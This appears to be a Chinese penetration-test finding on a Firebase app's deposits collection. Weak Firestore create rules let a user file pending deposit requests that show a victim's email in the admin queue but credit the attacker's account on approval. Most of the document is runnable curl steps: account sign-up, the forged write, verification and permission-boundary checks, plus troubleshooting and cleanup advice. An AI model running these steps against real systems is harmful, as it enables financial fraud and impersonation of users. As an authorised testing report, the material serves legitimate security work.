# Firestore `deposits` create 只校验 `status=='pending'` → 冒用受害邮箱注入伪造充值单（管理端审核队列投毒）

同项目同根因（Firestore 规则缺字段级校验）的其它面，**集合与暴露面不同，勿混用**：
- `balance_history` create 不校验 userId/userEmail → 伪造资金流水记录（管理员账本视图污染）
- `transfers` create 只校验 senderUid → 伪造「已完成」P2P 转账流水
- `withdrawals` create 不校验 status → 自建 approved/paid 提现单（自审批）
- `withdrawals` create 只插 pending → 绕过 requestWithdrawal 云函数余额校验
- `users/{uid}` PATCH → 自增 balance / 自过 KYC（role 除外）
- `system_notifications` 读侧只校验登录态 → 跨用户读取

本条是**充值审核面**，与上面几条的关键差别：写入的文档会进入**管理端待审队列**，
且审批时按 `userId` 入账、展示时按 `userEmail` 展示 —— 两者可被写作者故意拆开。

```
写入者 B（attacker）: userId   = B.uid       ← 审批后钱进这里
                      userEmail= A.email     ← 管理端看到的是这里
管理端队列: collection('deposits').orderBy('createdAt','desc')   ← 全量，无按人隔离
管理端审批: lv(doc.userId) → users/{B.uid}.balance += amount + 写 balance_history
受害者 A 的充值历史: where('userEmail','==',A.email).orderBy('createdAt','desc')  ← 也会看到
```

## 一、前置条件
1. 目标前端可取 Firebase Web 配置（`/__/firebase/init.json`、`init.js` 或主 bundle 的 `firebaseConfig`）
   → `projectId` + `apiKey`。apiKey 公开，复现时现取，不入库存原值。
2. 项目开放 Email/Password 自助注册（`accounts:signUp` 不返回 `OPERATION_NOT_ALLOWED` /
   `ADMIN_ONLY_OPERATION`），注册后 `role=client`。
3. 已知受害者 A 的邮箱与 uid。邮箱可从 `system_notifications` 等读侧缺口拿；uid 用于构造
   「显示 A、入账 B」的错位文档（若只想让 A 看到伪造单，uid 可先填已知值）。
4. 字段名必须与前端/管理端一致。先从 bundle grep 三个点：
   - 用户侧充值历史订阅：`query(collection(db,'deposits'), where('userEmail','==',user.email), orderBy('createdAt','desc'))`
   - 管理端队列订阅：`collection('deposits')` + `orderBy('createdAt','desc')`
   - 管理端审批：按 `doc.userId` 调入账函数（对 `users/{uid}` 做 `increment(amount)` 并写 `balance_history`）
   字段名/类型不对，写进去的文档不会被任何页面渲染，也不会进队列。
5. 文档时间字段 `createdAt` 用 RFC3339 `timestampValue`，排在最前的更容易被管理员先看到。

## 二、复现
```bash
PID='<projectId>'; KEY='<web apiKey>'
BASE="https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents"

# 0) 取配置（不要猜）
curl -sS https://<TARGET>/__/firebase/init.json

# 1) 两个普通账号：B=写入方，A=受害者
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<B_mail>","password":"<pw>","returnSecureToken":true}'
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<A_mail>","password":"<pw>","returnSecureToken":true}'
B_UID='<B.localId>'; B_IDT='<B.idToken>'
A_UID='<A.localId>'; A_IDT='<A.idToken>'

# 2) 核心：B 用自己的 idToken 写一条 pending 充值单
#    userId=B（钱将来进 B），userEmail=A（队列里显示 A）
curl -sS -X POST "$BASE/deposits" \
  -H "Authorization: Bearer $B_IDT" -H 'Content-Type: application/json' \
  -d "{\"fields\":{
    \"userId\":{\"stringValue\":\"$B_UID\"},
    \"userEmail\":{\"stringValue\":\"<A_mail>\"},
    \"amount\":{\"doubleValue\":999.99},
    \"currency\":{\"stringValue\":\"USDT\"},
    \"method\":{\"stringValue\":\"crypto\"},
    \"proofUrl\":{\"stringValue\":\"<任意占位凭证名>\"},
    \"status\":{\"stringValue\":\"pending\"},
    \"createdAt\":{\"timestampValue\":\"2026-11-10T03:31:05Z\"}}}"
# 判据：HTTP 200，name = .../documents/deposits/<docid>，fields 原样未被服务端改写

# 3) 受害者视角：A 用自己的 token 单文档读
curl -sS "$BASE/deposits/<docid>" -H "Authorization: Bearer $A_IDT"
# 期望 200，amount/status/userId 原样（userId 是 B_UID）

# 4) 受害者页面同款查询（这就是 A 的 Transaction History）
curl -sS -X POST "$BASE:runQuery" \
  -H "Authorization: Bearer $A_IDT" -H 'Content-Type: application/json' \
  -d "{\"structuredQuery\":{\"from\":[{\"collectionId\":\"deposits\"}],
    \"where\":{\"fieldFilter\":{\"field\":{\"fieldPath\":\"userEmail\"},
      \"op\":\"EQUAL\",\"value\":{\"stringValue\":\"<A_mail>\"}}}}}"
# 期望 200，结果里含该伪造单

# 5) 缺口定位：同一文档换 B 的 token 读 → 期望 403 PERMISSION_DENIED
curl -sS -o /dev/null -w '%{http_code}\n' "$BASE/deposits/<docid>" \
  -H "Authorization: Bearer $B_IDT"

# 6) 自审批边界（必做）：PATCH pending→approved 应被规则挡住
curl -sS -X PATCH "$BASE/deposits/<docid>?updateMask.fieldPaths=status" \
  -H "Authorization: Bearer $B_IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{"status":{"stringValue":"approved"}}}'
# 期望 403 {"error":{"code":403,"message":"Missing or insufficient permissions.","status":"PERMISSION_DENIED"}}
# 再用 A 的 token 做一次同样 PATCH，并对 status=approved/completed 直接 create 一次，均期望 403

# 7) 资金面与异步面：写入本身不应有入账/触发器
curl -sS "$BASE/users/$A_UID" -H "Authorization: Bearer $A_IDT"
curl -sS "$BASE/users/$B_UID" -H "Authorization: Bearer $B_IDT"
curl -sS -X POST "$BASE:runQuery" \
  -H "Authorization: Bearer $B_IDT" -H 'Content-Type: application/json' \
  -d "{\"structuredQuery\":{\"from\":[{\"collectionId\":\"system_notifications\"}],
    \"where\":{\"fieldFilter\":{\"field\":{\"fieldPath\":\"targetUserId\"},
      \"op\":\"EQUAL\",\"value\":{\"stringValue\":\"$B_UID\"}}}}}"
```

## 三、判据
- **写入成立**：create 200，`name` 带新 docid，`fields` 中 `userId` 与 `userEmail` 保持人为错位、
  `status=pending` 未被服务端改写。若规则把 `userId` 强制回写成 `request.auth.uid`，本面不成立。
- **受害者可见成立**：用**受害者 A 自己**的 idToken 单文档 GET 与 `runQuery where userEmail==A.email`
  都能拿到该单 —— 这是「A 的充值历史会渲染」的直接证据，不能只凭写入方回显。
- **缺口定位**：同一 GET 用写入方 B 的 token → 403，说明读侧按 `userEmail==auth.token.email` 隔离，
  而 create 侧完全没校验归属。
- **管理端影响面**：静态确认 Admin bundle 用 `collection('deposits').orderBy('createdAt','desc')`
  订阅全量队列（无按人过滤），且审批按 `doc.userId` 入账 → 队列里显示 A 的邮箱、批准后给 B 加余额。
  这一步必须静态证据，否则只能定级为「记录伪造」。
- **定级边界**：`users/*.balance` 前后不变、无 `system_notifications` 触发器产物、
  pending→approved 的 PATCH 对本人 403 ⇒ 普通号不能自审批，成立的是**审核队列定向投毒**，
  不是自动入金。

## 四、边界（最值钱的负向结论）
1. `PATCH .../deposits/<docid>` 改 `status=approved` 对写入方本人也 403（受害者改自己的单同样 403）。
2. 直接 `create` 一份 `status=approved`（或 `completed`）同样 403 —— 该集合 create 只放行 pending。
3. 写入 pending 单**不产生任何余额变动**，未观察到 Firestore onWrite 触发器 / Cloud Functions /
   后端定时任务把 pending 单转成余额；`system_notifications` 也没有新文档。
4. 因此危害依赖**人工审批**：管理员在队列里看到「A 的邮箱 + 自选金额 + 自选证明图」并点通过时，
   才会按 `userId`（=B）入账。这条链的价值在于「诱导审批」，而不是自动化拿钱。
5. 若目标后续把 `orderBy('createdAt')` 换成 `serverTimestamp()` 或加上 `userId==auth.uid` 校验，
   本面即失效。

## 五、失败时的常见原因
| 现象 | 原因 |
|---|---|
| create 403 PERMISSION_DENIED | create 规则已要求 `request.resource.data.userId == request.auth.uid`，或 status 白名单变了 |
| 200 但 A 的 runQuery 查不到 | 前端查询字段不是 `userEmail`（去 bundle grep 订阅函数确认是 userEmail/email/userId），或 `createdAt` 类型不对导致排序过滤异常 |
| 200 但管理端队列不显示 | 缺队列渲染必需字段（如 `method`/`proofUrl`/`currency`），或 `createdAt` 不是 `timestampValue` |
| A 单文档 GET 403 但 runQuery 200 | 单文档读规则比 list 严，以 runQuery 为准，不要把 GET 403 误判成「读不到」 |
| 400 INVALID_ARGUMENT | 类型写错：金额 `doubleValue`/`integerValue`，时间 `timestampValue`（RFC3339），布尔 `booleanValue` |
| 404 NOT_FOUND | 路径漏 `databases/(default)`（括号必须保留）或集合名拼错 |
| signUp OPERATION_NOT_ALLOWED | 注册已关；改为注册页人工注册后从浏览器 localStorage 的 `firebase:authUser` 取 idToken |
| 无法得知受害者邮箱/uid | 先用同项目其它读侧缺口（如 `system_notifications.targetUserId`、`users` list）取，不要编造 |
| PATCH 返回 200 | 目标连 update 隔离都没做，属更严重的自审批面，需重写定级与报告 |

## 六、清洗与合规
create 会在生产库 `deposits` 留下真实 pending 文档，且规则通常不允许 DELETE。
必须记录全部 docid 交甲方在控制台/后台清理，并在报告中说明这是伪造单、不含真实资金、未被审批。
不要反复制造；正文与报告不要写受害者真实邮箱/姓名/uid，一律占位。

## 七、验证记录
task#242 / finding#243（verdict=verified、status=confirmed），2026-11-10 03:27–03:33 UTC，直连 Firestore REST v1：
- B（role=client）POST `.../documents/deposits` {userId=B, userEmail=A, amount=999.99, currency=USDT,
  method=crypto, status=pending, createdAt=2026-11-10T03:31:05Z} → 200，doc `jILaOh0H5sv8gLHLDTaH`。
- A 用自身 token GET 该 doc → 200（amount=999.99、status=pending、userId=B）；B 用自身 token 同路径 → 403。
- A `runQuery deposits where userEmail==A.email` → 200，返回 3 条 pending，含该伪造单。
- A/B 各自 PATCH status=approved → 均 403 PERMISSION_DENIED；approved/completed 的 create 亦 403。
- `users/A`、`users/B` 的 balance 注入前后均 100（doubleValue）；`system_notifications` runQuery → 200 空。
- 静态：用户侧 `Assets-*.js` 用 `where('userEmail','==',user.email)` + `orderBy('createdAt','desc')`；
  管理端 `Admin-*.js` 队列订阅 `collection('deposits')` + `orderBy('createdAt','desc')`，审批按
  `i.userId` 调入账函数；`depositService-*.js` 为队列数据源。